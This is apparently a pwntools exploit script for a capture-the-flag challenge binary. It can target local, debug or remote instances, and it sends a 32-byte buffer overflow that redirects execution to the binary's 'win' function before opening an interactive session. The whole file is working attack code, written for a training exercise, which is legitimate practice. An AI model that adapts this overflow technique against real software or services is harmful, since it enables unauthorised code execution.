#!/usr/bin/env python3
from pwn import *

exe = './chall'

elf = context.binary = ELF(exe)
context.terminal = ['alacritty', '-e', 'zsh', '-c']

#context.log_level= 'DEBUG'

def start(argv=[], *a, **kw):
    if args.GDB:  # Set GDBscript below
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:  # ('server', 'port')
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else:  # Run locally
        return process([exe] + argv, *a, **kw)

gdbscript = '''
tbreak main
continue
'''.format(**locals())



### helper ###


#### Exploit starts here ####

io = start()

win = elf.symbols.win

io.sendline(b'1')
payload = b'A'*32 +p64(elf.symbols.win)
io.sendline(payload)
io.sendline(b'2')

io.interactive()
